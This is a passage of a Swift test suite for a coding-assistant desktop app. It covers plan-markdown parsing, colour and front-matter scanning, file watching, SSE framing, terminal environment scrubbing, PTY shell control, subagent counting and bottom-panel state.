    # Plan — Fix the dashboards

    1. [ ] **Verify** the metric names on prod
    2. [ ] **Fix** the six dashboards
    3. [ ] **Ship** via the tag pipeline

    Sources:
    - [ ] [Grafana best practices](https://grafana.com/docs/best-practices/)
    - [ ] [Shared log dashboards](https://example.com/log-dashboards)
    - [x] [Repeating panels](https://example.com/repeating)
    """

    runner.test("bullets under a Sources: heading are not steps") {
        let steps = PlanParser.steps(from: planWithSources)
        runner.expect(steps.count, equals: 3, "3 steps, not 6")
        let all = steps.map(\.content).joined(separator: " | ")
        runner.expect(!all.contains("https://"), "no URL became a step")
    }

    runner.test("the heading matches its common spellings") {
        for h in ["Sources:", "## References", "**See also**", "Further reading", "sources"] {
            runner.expect(PlanParser.isReferenceHeading(h), "'\(h)' opens a reference section")
        }
        runner.expect(!PlanParser.isReferenceHeading("1. Source the config from Vault"), "a step mentioning 'source' is not a heading")
        runner.expect(!PlanParser.isReferenceHeading("Sources of truth: the ADR and the graph"), "prose is not a heading")
    }

    runner.test("a link-only bullet is dropped even OUTSIDE a reference section") {
        let plan = "1. [ ] Do the work\n2. [ ] [Just a link](https://example.com)\n3. [ ] More work"
        runner.expect(PlanParser.steps(from: plan).count, equals: 2, "the citation is skipped")
    }

    runner.test("a step that CONTAINS a link is still a step") {
        let plan = "1. [ ] Follow [the guide](https://example.com) to migrate\n2. [ ] Verify"
        runner.expect(PlanParser.steps(from: plan).count, equals: 2, "prose + link is work")
    }

    runner.test("redriveSteps DROPS stored citation-steps rather than demoting them") {
        let stale = [
            PlanStep(content: "Verify the metric names on prod", status: "completed"),
            PlanStep(content: "Fix the six dashboards", status: "in_progress"),
            PlanStep(content: "Ship via the tag pipeline", status: "pending"),
            PlanStep(content: "[Grafana best practices](https://grafana.com/docs/best-practices/)", status: "pending"),
            PlanStep(content: "[Repeating panels](https://example.com/repeating)", status: "in_progress"),
        ]
        let fixed = PlanProgress.redriveSteps(text: planWithSources, existing: stale)
        runner.expect(fixed.count, equals: 3, "the two citations are gone")
        runner.expect(fixed.last?.subtasks.isEmpty == true, "and were NOT nested under the last real step")
        runner.expect(fixed[1].status, equals: "in_progress", "real step statuses survive")
    }

    runner.test("render leaves the Sources block untouched — no checkboxes, no injections") {
        var plan = Plan(id: "p", title: "t", text: planWithSources, path: nil,
                        steps: PlanParser.steps(from: planWithSources))
        plan.steps[0].status = "completed"
        plan.steps[1].subtasks = [TodoItem(content: "Fix service-health.json", status: "completed", activeForm: nil)]
        let out = PlanFile.render(plan)
        runner.expect(out.contains("1. [x] **Verify**"), "step 1 overlaid")
        runner.expect(out.contains("  - [x] Fix service-health.json"), "sub-task injected under step 2")
        // The reference lines pass through byte-for-byte.
        runner.expect(out.contains("- [ ] [Grafana best practices](https://grafana.com/docs/best-practices/)"), "source line verbatim")
        runner.expect(out.contains("- [x] [Repeating panels](https://example.com/repeating)"), "source line verbatim, box preserved")
        runner.expect(out.components(separatedBy: "Fix service-health.json").count == 2, "sub-task injected exactly once")
    }

    runner.test("render does NOT re-append a rephrased step that is already in the text") {
        // The model shortened step 2's wording in TodoWrite; the exact-id match
        // misses, but the fuzzy match must catch it — otherwise it is appended,
        // echoed back, and appended again on every render.
        var plan = Plan(id: "p", title: "t", text: planWithSources, path: nil,
                        steps: PlanParser.steps(from: planWithSources))
        plan.steps[1] = PlanStep(content: "Fix the six dashboards against verified names", status: "in_progress")
        let once = PlanFile.render(plan)
        // The source line (`**Fix** the six dashboards`) stays; the rephrased
        // wording must NOT be appended as a second copy.
        runner.expect(once.contains("2. [ ] **Fix** the six dashboards"), "original line kept")
        runner.expect(!once.contains("- [ ] Fix the six dashboards against verified names"),
                      "rephrased step is not appended")
        // Simulate the echo loop: adopt the rendered output as the new source text.
        plan.text = once
        let twice = PlanFile.render(plan)
        runner.expect(!twice.contains("- [ ] Fix the six dashboards against verified names"),
                      "still not appended after a round-trip")
        runner.expect(twice.components(separatedBy: "the six dashboards").count == 2,
                      "exactly one line mentions the step after a round-trip")
    }

    runner.test("a genuinely new step (no line in the text) is still appended") {
        var plan = Plan(id: "p", title: "t", text: planWithSources, path: nil,
                        steps: PlanParser.steps(from: planWithSources))
        plan.steps.append(PlanStep(content: "Additional work: rotate the metrics API key", status: "pending"))
        let out = PlanFile.render(plan)
        runner.expect(out.contains("- [ ] Additional work: rotate the metrics API key"), "discovered work lands in the file")
    }
}

// MARK: - Plan parser: DoD bullets are criteria, not steps; [x] reads back
//
// Observed 2026-09-07 on a real plan ("Close the last 7 backlog items"): the
// Golden Rule 8 template puts the Definition of Done as column-0 `- [ ]`
// bullets above the numbered steps, so the top-level matcher counted 13
// "steps" in a plan with 8. TodoWrite `[N]` tags never aligned, the ADR-0052
// rebase guard distrusted every batch, and 47 restatement sub-tasks piled up
// under "Ship". Separately, re-seeding from the RENDERED file showed 0/13:
// `stepText` kept the `[x]` prefix, so a checked step's id normalized to
// "x …" and could never match its own recovery id from `completedStepIds`.
runner.suite("PlanParser · DoD criteria + checkbox read-back") {

    let planWithDoD = """
    # Plan — Close the backlog items

    **Definition of Done**
    - [ ] Items resolved with evidence
    - [ ] make fast green and vitest green
    - [ ] MR opened against main

    1. [ ] **Sweep** the listed files
    2. [ ] **Fix** the backup schedule display
    3. [ ] **Ship** via MR
    """

    runner.test("bullets under a Definition of Done heading are not steps") {
        let steps = PlanParser.steps(from: planWithDoD)
        runner.expect(steps.count, equals: 3, "3 steps, not 6")
        let all = steps.map(\.content).joined(separator: " | ")
        runner.expect(!all.contains("Items resolved with evidence"), "no criterion became a step")
    }

    runner.test("the criteria heading matches its common spellings") {
        for h in ["**Definition of Done**", "## Scope of Done", "Definition of Done:", "Acceptance criteria", "definition of done"] {
            runner.expect(PlanParser.isCriteriaHeading(h), "'\(h)' opens a criteria block")
        }
        runner.expect(!PlanParser.isCriteriaHeading("1. Write the Definition of Done first"), "a step mentioning DoD is not a heading")
        runner.expect(!PlanParser.isCriteriaHeading("The Definition of Done lives in docs/"), "prose is not a heading")
    }

    runner.test("the criteria block ends at the first non-bullet line") {
        let plan = """
        **Definition of Done**
        - [ ] criterion one
        - [ ] criterion two

        1. [ ] Real step
        - [ ] Another real step (bullet steps after the block still count)
        """
        let steps = PlanParser.steps(from: plan)
        runner.expect(steps.count, equals: 2, "criteria excluded, both steps kept")
        runner.expect(steps.first?.content.contains("Real step") == true, "numbered step survives")
    }

    runner.test("a checked step line seeds status completed, unchecked pending") {
        let rendered = """
        # Plan — t

        1. [x] Done already
        2. [ ] Still open
        """
        let steps = PlanParser.steps(from: rendered)
        runner.expect(steps.count, equals: 2, "two steps")
        runner.expect(steps[0].status, equals: "completed", "[x] reads back as completed")
        runner.expect(steps[1].status, equals: "pending", "[ ] stays pending")
    }

    runner.test("a checked step's id matches its own recovery id (box stripped)") {
        let rendered = "1. [x] Sweep the listed files\n2. [ ] Ship via MR"
        let seeded = PlanParser.steps(from: rendered)
        let recovered = PlanFile.completedStepIds(inRenderedFile: rendered)
        runner.expect(recovered.contains(seeded[0].id), "seeded id and recovered id agree")
        runner.expect(!seeded[0].id.hasPrefix("x "), "no 'x' leaks into the id")
    }

    runner.test("render passes DoD lines through verbatim — no overlay, no injections") {
        var plan = Plan(id: "p", title: "t", text: planWithDoD, path: nil,
                        steps: PlanParser.steps(from: planWithDoD))
        plan.steps[0].status = "completed"
        plan.steps[0].subtasks = [TodoItem(content: "nightly-backup-dump.sh", status: "completed", activeForm: nil)]
        let out = PlanFile.render(plan)
        runner.expect(out.contains("1. [x] **Sweep**"), "step 1 overlaid")
        runner.expect(out.contains("- [ ] Items resolved with evidence"), "criterion line verbatim")
        runner.expect(!out.contains("- [ ] [ ] Items"), "no double box on a criterion")
        runner.expect(out.components(separatedBy: "nightly-backup-dump.sh").count == 2, "sub-task lands under its step, not the DoD")
    }

    runner.test("redriveSteps heals a spine that absorbed DoD bullets as steps") {
        let stale = [
            PlanStep(content: "Items resolved with evidence", status: "completed"),
            PlanStep(content: "make fast green and vitest green", status: "completed"),
            PlanStep(content: "MR opened against main", status: "completed"),
            PlanStep(content: "Sweep the listed files", status: "completed"),
            PlanStep(content: "Fix the backup schedule display", status: "in_progress"),
            PlanStep(content: "Ship via MR", status: "pending"),
        ]
        let fixed = PlanProgress.redriveSteps(text: planWithDoD, existing: stale)
        runner.expect(fixed.count, equals: 3, "the three criteria are gone")
        runner.expect(fixed[0].status, equals: "completed", "real step statuses survive")
        runner.expect(fixed[1].status, equals: "in_progress", "in-flight step survives")
    }
}

// MARK: - Source decorations (colour swatches + Markdown front matter)

runner.suite("SourceDecorations") {
    runner.test("hex literals scan in every accepted width") {
        let hits = ColorLiteralScanner.scan("a #28527a b #abc c #11223344 d 0xFF8800")
        runner.expect(hits.count, equals: 4, "four literals")
        // #28527a -> 40/82/122
        runner.expect(Int((hits[0].red * 255).rounded()), equals: 40, "6-digit red")
        runner.expect(Int((hits[0].green * 255).rounded()), equals: 82, "6-digit green")
        // #abc expands to #aabbcc
        runner.expect(Int((hits[1].red * 255).rounded()), equals: 170, "3-digit expands each nibble")
        // 8 digits are RRGGBBAA, so alpha is the LAST byte
        runner.expect(Int((hits[2].alpha * 255).rounded()), equals: 68, "8-digit alpha is trailing")
        runner.expect(Int((hits[3].red * 255).rounded()), equals: 255, "0x prefix accepted")
    }

    runner.test("a hex run glued to a word, or of the wrong width, is not a colour") {
        runner.expect(ColorLiteralScanner.scan("id#123456x").isEmpty, "trailing word char rejected")
        runner.expect(ColorLiteralScanner.scan("#12345").isEmpty, "5 digits is not a colour")
        runner.expect(ColorLiteralScanner.scan("#1234567").isEmpty, "7 digits is not a colour")
    }

    runner.test("rgb() and rgba() parse, and out-of-range channels are refused") {
        let hits = ColorLiteralScanner.scan("rgb(255, 0, 136) and rgba(0,0,0,0.5) and rgb(300,0,0)")
        runner.expect(hits.count, equals: 2, "the 300 channel is not a colour")
        runner.expect(Int((hits[0].blue * 255).rounded()), equals: 136, "rgb blue")
        runner.expect(hits[1].alpha, equals: 0.5, "rgba alpha")
    }

    runner.test("the scan is capped so a generated palette cannot stall a keystroke") {
        let many = Array(repeating: "#28527a", count: 900).joined(separator: " ")
        runner.expect(ColorLiteralScanner.scan(many, limit: 100).count, equals: 100, "limit honoured")
    }

    runner.test("ranges point at the literal in the original string") {
        let text = "primary: \"#28527a\""
        let hit = ColorLiteralScanner.scan(text)[0]
        let ns = text as NSString
        runner.expect(ns.substring(with: NSRange(location: hit.location, length: hit.length)),
                      equals: "#28527a", "range round-trips")
    }

    runner.test("front matter flattens nested keys and returns the body") {
        let doc = """
        ---
        name: Sample App
        colors:
          primary: "#28527a"
          state-success: "#1f6feb"
        ---
        # Heading

        Body text.
        """
        let out = MarkdownFrontMatterParser.split(doc)
        runner.expect(out.frontMatter.count, equals: 3, "three leaf values")
        runner.expect(out.frontMatter[0].key, equals: "name", "top-level key")
        runner.expect(out.frontMatter[1].key, equals: "colors.primary", "nested key is dotted")
        runner.expect(out.frontMatter[1].value, equals: "#28527a", "quotes stripped")
        runner.expect(out.body.hasPrefix("# Heading"), "body starts after the closing fence")
    }

    runner.test("a document without front matter is returned untouched") {
        let doc = "# Just a heading\n\nBody."
        let out = MarkdownFrontMatterParser.split(doc)
        runner.expect(out.frontMatter.isEmpty, "no pairs")
        runner.expect(out.body, equals: doc, "body is the whole document")
    }

    runner.test("an unclosed opening fence is a rule, not front matter") {
        let doc = "---\nname: x\n\nstill body"
        let out = MarkdownFrontMatterParser.split(doc)
        runner.expect(out.frontMatter.isEmpty, "no pairs without a closing fence")
        runner.expect(out.body, equals: doc, "nothing consumed")
    }

    runner.test("dedent closes a nested scope so a later top-level key is not dotted") {
        let doc = """
        ---
        colors:
          primary: "#111111"
        typography: sans
        ---
        body
        """
        let out = MarkdownFrontMatterParser.split(doc)
        runner.expect(out.frontMatter[1].key, equals: "typography", "scope popped on dedent")
    }
}

// MARK: - FileSystemWatcher (real FSEvents against a temp directory)

runner.suite("FileSystemWatcher") {
    runner.test("ignores paths the file tree would never render") {
        let w = FileSystemWatcher(path: "/tmp") {}
        runner.expect(w.isRelevant("/p/src/main.swift"), "a source file is relevant")
        runner.expect(w.isRelevant("/p/.marvin/backlog/x.md"), ".marvin IS shown, so it counts")
        runner.expect(!w.isRelevant("/p/.git/index.lock"), ".git churn is ignored")
        runner.expect(!w.isRelevant("/p/node_modules/x/y.js"), "node_modules ignored")
        runner.expect(!w.isRelevant("/p/graphify-out/cache/a.json"), "graph cache ignored")
        runner.expect(!w.isRelevant("/p/apps/web/dist/bundle.js"), "nested build output ignored")
        runner.expect(!w.isRelevant("/p/.marvin/worktrees/tab-x/src/a.ts"), "another tab's checkout ignored: the tree skips it")
        runner.expect(!w.isRelevant("/p/.claude/worktrees/w/a.ts"), "Claude Code's checkouts ignored too")
        runner.expect(w.isRelevant("/p/src/worktrees/a.ts"), "a project's own folder of that name counts")
        let inBuild = FileSystemWatcher(path: "/home/build/proj") {}
        runner.expect(inBuild.isRelevant("/home/build/proj/src/a.ts"), "where the project lives says nothing about its files")
        runner.expect(!inBuild.isRelevant("/home/build/proj/build/a.o"), "its own build output is still ignored")
    }

    runner.test("fires on a real file creation inside the watched directory") {
        let dir = URL(fileURLWithPath: NSTemporaryDirectory())
            .appendingPathComponent("marvin-fswatch-\(UUID().uuidString)")
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let fired = Locked(false)
        let w = FileSystemWatcher(path: dir.path) { fired.set(true) }
        w.start()

        // The watcher delivers on the MAIN queue (its consumer is SwiftUI), so
        // the wait has to RUN the main run loop rather than block it. Blocking
        // on a semaphore here reported a false failure and sent the first
        // investigation after a decoding bug that did not exist.
        //
        // On a busy machine both the watch and its report come late: the queue
        // behind it has a low priority. So a new file each half second, and a
        // limit that only a watcher that never fires reaches.
        let deadline = Date().addingTimeInterval(60)
        var files = 0
        while !fired.get(), Date() < deadline {
            files += 1
            try? "hello".write(to: dir.appendingPathComponent("new-\(files).txt"), atomically: true, encoding: .utf8)
            let next = Date().addingTimeInterval(0.5)
            while !fired.get(), Date() < next { pumpRunLoop(for: 0.05) }
        }
        w.stop()
        runner.expect(fired.get(), "watcher reported a new file within 60s (\(files) written)")
    }

    runner.test("stops delivering after stop()") {
        let dir = URL(fileURLWithPath: NSTemporaryDirectory())
            .appendingPathComponent("marvin-fswatch-\(UUID().uuidString)")
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let count = Locked(0)
        let w = FileSystemWatcher(path: dir.path) { count.set(count.get() + 1) }
        w.start()
        pumpRunLoop(for: 0.4)
        w.stop()
        try? "x".write(to: dir.appendingPathComponent("after-stop.txt"), atomically: true, encoding: .utf8)
        pumpRunLoop(for: 1.0)
        runner.expect(count.get(), equals: 0, "no callbacks after stop")
    }
}

runner.suite("SSEFrameParser") {
    /// Feed a whole response body through the parser, the way a byte stream
    /// arrives, and collect every frame it produced.
    func frames(_ body: String) -> [SSEFrame] {
        var parser = SSEFrameParser()
        var out = parser.consume(contentsOf: Array(body.utf8))
        if let tail = parser.finish() { out.append(tail) }
        return out
    }

    // THE regression. This is the exact body `/api/terminal/run` sends for
    // `pwd`, and `for try await line in bytes.lines` framed zero events from
    // it because Foundation never yields the empty line between them.
    runner.test("splits a real terminal response into one frame per event") {
        // Exactly what /api/terminal/run sends for `pwd`.
        let body =
            "event: started\ndata: {\"pid\":4242}\n\n"
            + "event: stdout\ndata: {\"data\":\"/Users/me/proj\\n\"}\n\n"
            + "event: exit\ndata: {\"code\":0,\"durationMs\":7}\n\n"
        let got = frames(body)
        runner.expect(got.count, equals: 3, "three events, not one run-on buffer")
        runner.expect(got.first?.name, equals: "started", "first event name")
        runner.expect(got.first?.data, equals: #"{"pid":4242}"#, "first event payload")
        runner.expect(got.last?.name, equals: "exit", "exit event is emitted")
        // The missing exit line was the fingerprint of the bug in the UI.
        runner.expect(got.last?.data, equals: #"{"code":0,"durationMs":7}"#, "exit payload")
    }

    runner.test("an empty line with nothing buffered is not a frame") {
        // Heartbeat blank lines must not synthesise empty events.
        runner.expect(frames("\n\n\n").isEmpty, "blank lines alone produce nothing")
    }

    runner.test("ignores comments, id and retry fields") {
        let got = frames(": keep-alive\nid: 7\nretry: 500\nevent: ping\ndata: {}\n\n")
        runner.expect(got.count, equals: 1, "one frame")
        runner.expect(got.first?.name, equals: "ping", "name survives the noise")
        runner.expect(got.first?.data, equals: "{}", "data survives the noise")
    }

    runner.test("joins repeated data lines with a newline") {
        let got = frames("event: e\ndata: one\ndata: two\n\n")
        runner.expect(got.first?.data, equals: "one\ntwo", "multi-line data")
    }

    runner.test("strips exactly one space after the colon") {
        let got = frames("event: e\ndata:  padded\n\n")
        runner.expect(got.first?.data, equals: " padded", "second space is payload")
    }

    runner.test("frames identically whether the wire uses LF or CRLF") {
        let lf = frames("event: e\ndata: {\"a\":1}\n\n")
        let crlf = frames("event: e\r\ndata: {\"a\":1}\r\n\r\n")
        runner.expect(crlf.count, equals: lf.count, "same frame count")
        runner.expect(crlf.first?.data, equals: lf.first?.data, "same payload")
    }

    runner.test("reassembles an event split across arbitrary byte chunks") {
        // The real failure mode is a payload arriving in pieces: a 10 KB
        // cli.event does not land in one read.
        let body = "event: stdout\ndata: {\"data\":\"hello world\"}\n\n"
        var parser = SSEFrameParser()
        var got: [SSEFrame] = []
        for byte in Array(body.utf8) {
            if let f = parser.consume(byte) { got.append(f) }
        }
        if let tail = parser.finish() { got.append(tail) }
        runner.expect(got.count, equals: 1, "one frame from byte-at-a-time feeding")
        runner.expect(got.first?.data, equals: #"{"data":"hello world"}"#, "payload intact")
    }

    runner.test("flushes a truncated event that never got its blank line") {
        let got = frames("event: stdout\ndata: {\"data\":\"partial\"}")
        runner.expect(got.count, equals: 1, "trailing event is not discarded")
        runner.expect(got.first?.name, equals: "stdout", "name preserved")
    }
}

runner.suite("TerminalEnvironment") {
    runner.test("strips MARVIN's own credentials and keeps the user's") {
        let env = TerminalEnvironment.make(
            from: ["ANTHROPIC_API_KEY": "sk", "CLAUDE_CODE_OAUTH_TOKEN": "t", "NPM_TOKEN": "keep", "HOME": "/Users/x", "PATH": "/usr/bin:/bin"],
            columns: 120, rows: 40
        )
        runner.expect(env["ANTHROPIC_API_KEY"] == nil, "api key scrubbed")
        runner.expect(env["CLAUDE_CODE_OAUTH_TOKEN"] == nil, "oauth token scrubbed")
        runner.expect(env["NPM_TOKEN"], equals: "keep", "user token preserved")
        runner.expect(env["TERM"], equals: "xterm-256color", "TERM set")
        runner.expect(env["COLUMNS"], equals: "120", "COLUMNS set")
        runner.expect(env["PATH"]?.hasPrefix("/opt/homebrew/bin:") == true, "homebrew prepended")
        runner.expect(env["PATH"]?.contains("/Users/x/.local/bin") == true, "user local bin added")
        runner.expect(env["LANG"], equals: "en_US.UTF-8", "LANG defaulted")
    }
    runner.test("login shell argv0") {
        let sh = TerminalEnvironment.shell(from: ["SHELL": "/bin/zsh"])
        runner.expect(sh.path, equals: "/bin/zsh", "path")
        runner.expect(sh.argv0, equals: "-zsh", "argv0 marks a login shell")
        runner.expect(TerminalEnvironment.shell(from: [:]).path, equals: "/bin/zsh", "default shell")
    }
}

/// Spawn a deterministic /bin/sh on a pty and collect its output.
final class PTYHarness {
    let pty: PTYProcess
    private let buffer = Locked<String>("")
    private let exitStatus = Locked<Int32?>(nil)
    init(cwd: String = "/tmp", columns: Int = 80, rows: Int = 24, shell: String = "/bin/sh", arguments: [String] = []) throws {
        var env = TerminalEnvironment.make(from: ["PATH": "/usr/bin:/bin", "HOME": NSHomeDirectory()], columns: columns, rows: rows)
        env["PS1"] = ""  // no prompt noise in the output we assert on
        env["PROMPT"] = ""  // zsh's name for it
        let argv0 = (shell as NSString).lastPathComponent
        pty = try PTYProcess(executable: shell, argv0: argv0, arguments: arguments, environment: env, workingDirectory: cwd, columns: columns, rows: rows)
        pty.onOutput = { [buffer] data in buffer.set(buffer.get() + String(decoding: data, as: UTF8.self)) }
        pty.onExit = { [exitStatus] st in exitStatus.set(st) }
    }
    var output: String { buffer.get() }
    var exited: Int32? { exitStatus.get() }
    /// Poll until `output` contains `needle` (the run loop keeps spinning).
    @discardableResult
    func wait(for needle: String, timeout: TimeInterval = 5) -> Bool {
        let end = Date().addingTimeInterval(timeout)
        while Date() < end {
            if buffer.get().contains(needle) { return true }
            pumpRunLoop(for: 0.05)
        }
        return false
    }
    func waitExit(timeout: TimeInterval = 5) -> Int32? {
        let end = Date().addingTimeInterval(timeout)
        while Date() < end, exitStatus.get() == nil { pumpRunLoop(for: 0.05) }
        return exitStatus.get()
    }
}

runner.suite("PTYProcess") {
    runner.test("a real tty: output arrives and the shell sees a terminal") {
        guard let h = try? PTYHarness() else { runner.expect(false, "spawn"); return }
        h.pty.write("echo HELLO_$((1+1)); [ -t 0 ] && echo IS_TTY\n")
        runner.expect(h.wait(for: "HELLO_2"), "echo output received")
        runner.expect(h.wait(for: "IS_TTY"), "stdin is a tty")
        h.pty.terminate()
    }

    runner.test("cd persists across commands — the thing the old terminal could not do") {
        guard let h = try? PTYHarness() else { runner.expect(false, "spawn"); return }
        h.pty.write("cd /usr\n")
        h.pty.write("pwd\n")
        runner.expect(h.wait(for: "/usr\n") || h.wait(for: "/usr\r\n"), "pwd after cd shows /usr")
        h.pty.terminate()
    }

    // 2026-09-09: the spawn must ATTACH the tty. bash-as-sh attaches itself
    // at job-control init, which hid a spawn that attached nothing for a
    // week; zsh does not, and the user's Ctrl-C echoed `^C` and stopped
    // nothing. `zsh -f` (no rc files) is the shell this has to hold for.
    runner.test("the child owns the tty even when it is zsh, which does not attach itself") {
        guard let h = try? PTYHarness(shell: "/bin/zsh", arguments: ["-f"]) else { runner.expect(false, "spawn zsh"); return }
        h.pty.write("echo TTY_IS_$(ps -o tty= -p $$ | tr -d ' ')\n")
        runner.expect(h.wait(for: "TTY_IS_ttys"), "zsh reports a controlling tty, not ??")
        h.pty.write("sleep 30\n")
        pumpRunLoop(for: 0.4)
        h.pty.write(Data([0x03]))
        h.pty.write("echo ALIVE_AFTER\n")
        runner.expect(h.wait(for: "ALIVE_AFTER", timeout: 3), "zsh answers within 3s — sleep was killed by Ctrl-C")
        h.pty.terminate()
    }

    // THE gate for the rest of the terminal work: without a controlling
    // tty there is no foreground process group and 0x03 is swallowed.
    runner.test("Ctrl-C interrupts the foreground job") {
        guard let h = try? PTYHarness() else { runner.expect(false, "spawn"); return }
        h.pty.write("sleep 30\n")
        pumpRunLoop(for: 0.4)
        h.pty.write(Data([0x03]))
        h.pty.write("echo ALIVE_AFTER\n")
        runner.expect(h.wait(for: "ALIVE_AFTER", timeout: 3), "shell answers within 3s — sleep was killed")
        h.pty.terminate()
    }

    runner.test("window size reaches the child, before and after resize") {
        guard let h = try? PTYHarness(columns: 100, rows: 30) else { runner.expect(false, "spawn"); return }
        h.pty.write("stty size\n")
        runner.expect(h.wait(for: "30 100"), "initial 30x100")
        h.pty.resize(columns: 132, rows: 43)
        h.pty.write("stty size\n")
        runner.expect(h.wait(for: "43 132"), "after resize 43x132")
        h.pty.terminate()
    }

    runner.test("exit status is reported once, with the code") {
        guard let h = try? PTYHarness() else { runner.expect(false, "spawn"); return }
        h.pty.write("exit 3\n")
        let st = h.waitExit()
        runner.expect(st != nil, "onExit fired")
        runner.expect(st.flatMap(PTYProcess.exitCode(from:)), equals: 3, "exit code 3")
        runner.expect(!h.pty.isRunning, "isRunning false after exit")
    }

    runner.test("terminate() hangs the session up and nothing is left running") {
        guard let h = try? PTYHarness() else { runner.expect(false, "spawn"); return }
        h.pty.write("sleep 60\n")
        pumpRunLoop(for: 0.3)
        let pid = h.pty.pid
        h.pty.terminate(grace: 0.5)
        let st = h.waitExit(timeout: 4)
        runner.expect(st != nil, "shell exited after SIGHUP")
        pumpRunLoop(for: 0.3)
        // The whole process group must be gone — no orphan `sleep`.
        runner.expect(kill(-pid, 0) != 0, "process group gone (kill -pid,0 fails)")
    }
}

runner.suite("SubagentLedger") {
    func ev(_ json: String) -> Data { Data(json.utf8) }
    runner.test("counts dispatches by type, tracks running via task_started/notification") {
        var l = SubagentLedger()
        runner.expect(l.apply(cliEventData: ev(#"{"type":"assistant","message":{"content":[{"type":"tool_use","name":"Agent","input":{"subagent_type":"scout","prompt":"x"}},{"type":"tool_use","name":"Read","input":{}}]}}"#)), "dispatch counted")
        runner.expect(l.summary.dispatchedByType["scout"], equals: 1, "scout dispatched")
        runner.expect(l.apply(cliEventData: ev(#"{"type":"system","subtype":"task_started","task_id":"t1","task_type":"local_agent","subagent_type":"scout","is_backgrounded":true}"#)), "started")
        runner.expect(l.summary.running, equals: 1, "running 1")
        runner.expect(l.summary.background, equals: 1, "background 1")
        runner.expect(!l.apply(cliEventData: ev(#"{"type":"system","subtype":"task_started","task_id":"b1","task_type":"local_bash","description":"sleep"}"#)), "bash task ignored")
        runner.expect(l.apply(cliEventData: ev(#"{"type":"system","subtype":"task_notification","task_id":"t1","status":"completed"}"#)), "settled")
        runner.expect(l.summary.running, equals: 0, "running 0")
        runner.expect(l.summary.completed, equals: 1, "completed 1")
        runner.expect(!l.apply(cliEventData: ev(#"{"type":"system","subtype":"task_notification","task_id":"zzz","status":"completed"}"#)), "unknown task ignored")
    }
    // The graphify fan-out shape: several graph-extractor chunks dispatched in
    // ONE assistant message, interleaved with a thinking block. The popover
    // showed zero for these — not because the ledger missed them, but because
    // nothing fed it live (only the transcript-replay path called `apply`).
    // The wiring itself lives in a SwiftUI view and is not reachable from this
    // runner; this pins the parsing the wiring now depends on.
    runner.test("counts a fan-out of several subagents in one message, past a thinking block") {
        var l = SubagentLedger()
        let json = #"""
        {"type":"assistant","message":{"content":[
          {"type":"thinking"},
          {"type":"tool_use","name":"Agent","input":{"subagent_type":"graph-extractor","description":"graphify semantic extraction chunk 1/5"}},
          {"type":"tool_use","name":"Agent","input":{"subagent_type":"graph-extractor","description":"graphify semantic extraction chunk 2/5"}},
          {"type":"tool_use","name":"Agent","input":{"subagent_type":"advisor","description":"advisor: schema"}}
        ]}}
        """#
        runner.expect(l.apply(cliEventData: ev(json)), "fan-out counted")
        runner.expect(l.summary.dispatchedByType["graph-extractor"], equals: 2, "both chunks")
        runner.expect(l.summary.dispatchedByType["advisor"], equals: 1, "advisor alongside")
        runner.expect(l.summary.dispatched, equals: 3, "total across types")
    }
    runner.test("pre-rename Task dispatches and untyped dispatches still count") {
        var l = SubagentLedger()
        l.apply(cliEventData: ev(#"{"type":"assistant","message":{"content":[{"type":"tool_use","name":"Task","input":{"subagent_type":"advisor"}},{"type":"tool_use","name":"Agent","input":{"prompt":"p"}}]}}"#))
        runner.expect(l.summary.dispatchedByType["advisor"], equals: 1, "advisor via Task")
        runner.expect(l.summary.dispatchedByType["general-purpose"], equals: 1, "untyped = general-purpose")
        runner.expect(l.summary.dispatched, equals: 2, "total")
    }
}

runner.suite("BottomPanel") {
    runner.test("activating selects, and closes only when it is already the visible tab") {
        var st = BottomPanelState(isOpen: false, activeTab: .terminal)
        st = st.activating(.problems)
        runner.expect(st.isOpen, "opens")
        runner.expect(st.activeTab, equals: .problems, "selects problems")
        st = st.activating(.terminal)
        runner.expect(st.isOpen, "switching tab keeps it open")
        runner.expect(st.activeTab, equals: .terminal, "selects terminal")
        st = st.activating(.terminal)
        runner.expect(!st.isOpen, "clicking the visible tab closes (VS Code semantics)")
        runner.expect(st.activeTab, equals: .terminal, "selection remembered while closed")
    }

    runner.test("revealing never closes — a build task cannot hide its own output") {
        var st = BottomPanelState(isOpen: true, activeTab: .terminal)
        st = st.revealing(.terminal)
        runner.expect(st.isOpen, "still open after a second reveal")
        st = BottomPanelState(isOpen: false, activeTab: .graph).revealing(.problems)
        runner.expect(st.isOpen && st.activeTab == .problems, "opens on the revealed tab")
    }

    runner.test("toggled opens and closes without changing the selection") {
        let st = BottomPanelState(isOpen: true, activeTab: .graph).toggled()
        runner.expect(!st.isOpen, "closed")
        runner.expect(st.activeTab, equals: .graph, "selection kept")
        runner.expect(st.toggled().isOpen, "reopens")
    }
}

runner.suite("BottomPanelMigration") {
    runner.test("an existing user's several-panes-open layout resolves by precedence") {
        // The real shape on disk today: {terminal: true, preview: true}.
        let st = BottomPanelMigration.resolve(terminal: true, problems: false, preview: true, graph: false)
        runner.expect(st.isOpen, "open")
        runner.expect(st.activeTab, equals: .terminal, "terminal wins — it has running state")
        runner.expect(
            BottomPanelMigration.resolve(terminal: false, problems: true, preview: false, graph: true).activeTab,
            equals: .problems, "problems beats graph"
        )
    }

    runner.test("a legacy preview-only layout resolves to a CLOSED panel") {
        // Preview left the bottom panel — it is an editor surface now. An
        // existing install whose only open bottom pane was Preview must land
        // on a closed panel rather than on some arbitrary substitute tab:
        // their preview moved, it did not disappear, and silently opening
        // Terminal in its place would be a worse answer than opening nothing.
        let st = BottomPanelMigration.resolve(
            terminal: false, problems: false, preview: true, graph: false
        )
        runner.expect(!st.isOpen, "panel closed")
    }

    runner.test("preview is no longer a bottom tab at all") {
        runner.expect(BottomPanelTab.allCases.count, equals: 3, "problems, terminal, graph")
        runner.expect(
            BottomPanelTab.allCases.contains { $0.rawValue == "preview" } == false,
            equals: true, "no preview tab"
        )
        // The projection still WRITES the key, so an older build reading this
        // payload sees a boolean it understands rather than a missing field.
        let p = BottomPanelMigration.project(BottomPanelState(isOpen: true, activeTab: .terminal))
        runner.expect(p.preview, equals: false, "projected preview is always false now")
    }

    runner.test("no bottom pane on = closed, and the stored tab survives") {
        let st = BottomPanelMigration.resolve(terminal: false, problems: false, preview: false, graph: false, stored: .problems)
        runner.expect(!st.isOpen, "closed")
        runner.expect(st.activeTab, equals: .problems, "stored selection kept for next open")
        runner.expect(
